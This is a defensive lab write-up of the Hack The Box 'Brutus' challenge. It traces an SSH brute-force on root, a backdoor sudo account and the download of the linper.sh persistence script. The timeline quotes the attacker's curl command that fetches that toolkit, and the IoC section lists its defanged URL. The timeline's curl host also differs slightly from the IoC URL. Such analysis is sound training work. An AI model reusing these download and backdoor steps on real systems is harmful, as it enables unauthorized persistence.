# HTB Sherlock: Brutus — Linux SSH Brute Force & Persistence

**Lab:** Hack The Box (Sherlocks)  
**Target Host:** `ip-172-31-35-28` (Ubuntu / Confluence server)  
**Date of Activity:** March 6, 2024 (UTC)  
**Source IP:** `65.2.161.68`  
**Verdict:** True Positive  

---

## Summary
While reviewing `auth.log` and `wtmp` from `ip-172-31-35-28`, I identified a successful SSH brute-force attack coming from `65.2.161.68`. After guessing the `root` password, the attacker logged in, created a backdoor account named `cyberjunkie`, gave it `sudo` access, and pulled down a Linux persistence script (`linper.sh`) from GitHub.

---

## Key Findings & Timeline

* **06:31:31 UTC (`auth.log`):** `65.2.161.68` started hammering `sshd` with rapid login attempts against `admin`, `root`, and `backup`, triggering `MaxStartups` throttling.
* **06:32:44 UTC (`auth.log`):** One of the attempts succeeded (`Accepted password for root from 65.2.161.68`), opening SSH session `37`.
* **06:32:45 UTC (`wtmp`):** Confirmed an interactive shell session opened for `root` one second after authentication.
* **06:33:18 UTC (`auth.log`):** Inside that `root` session, the attacker ran `useradd` to create a new local user (`cyberjunkie`, UID `1002`) and set its password.
* **06:35:15 UTC (`auth.log`):** The attacker ran `usermod` to add `cyberjunkie` to the `sudo` group.
* **06:37:24 UTC (`auth.log`):** The initial `root` SSH session ended.
* **06:39:38 UTC (`auth.log`):** The attacker logged back in directly as `cyberjunkie` and ran `sudo /usr/bin/curl https://githubusercontent.com` to download a persistence toolkit.

---

## Indicators of Compromise (IoCs)
* **Attacker IP:** `65.2.161.68`
* **Backdoor Account:** `cyberjunkie` (UID 1002, member of `sudo`)
* **Downloaded Script:** `hxxps://raw.githubusercontent[.]com/montysecurity/linper/main/linper.sh`

---

## Evidence
<img width="1920" height="1200" alt="Screenshot (3)" src="https://github.com/user-attachments/assets/cd1c5247-f1a4-4a59-a44b-bccf3dfb61aa" />
<img width="1920" height="1200" alt="Screenshot (2)" src="https://github.com/user-attachments/assets/73104a54-f234-4547-9b48-28626ea8c23d" />
<img width="1920" height="1200" alt="Screenshot (1)" src="https://github.com/user-attachments/assets/86da6251-cc38-4415-80b3-f270d28517d6" />

---

## MITRE ATT&CK
* **T1110.001** – Brute Force: Password Guessing
* **T1136.001** – Create Account: Local Account
* **T1078.003** – Valid Accounts: Local Accounts
* **T1105** – Ingress Tool Transfer

---

## Remediation Steps
1. Block `65.2.161.68` at the firewall and isolate `ip-172-31-35-28` until cleanup is verified.
2. Delete the `cyberjunkie` user (`userdel -r cyberjunkie`) and check cron jobs, SSH `authorized_keys`, and shell startup files for anything left behind by `linper.sh`.
3. Rotate the `root` password, set `PermitRootLogin no` in `/etc/ssh/sshd_config`, and switch SSH to key-based authentication.
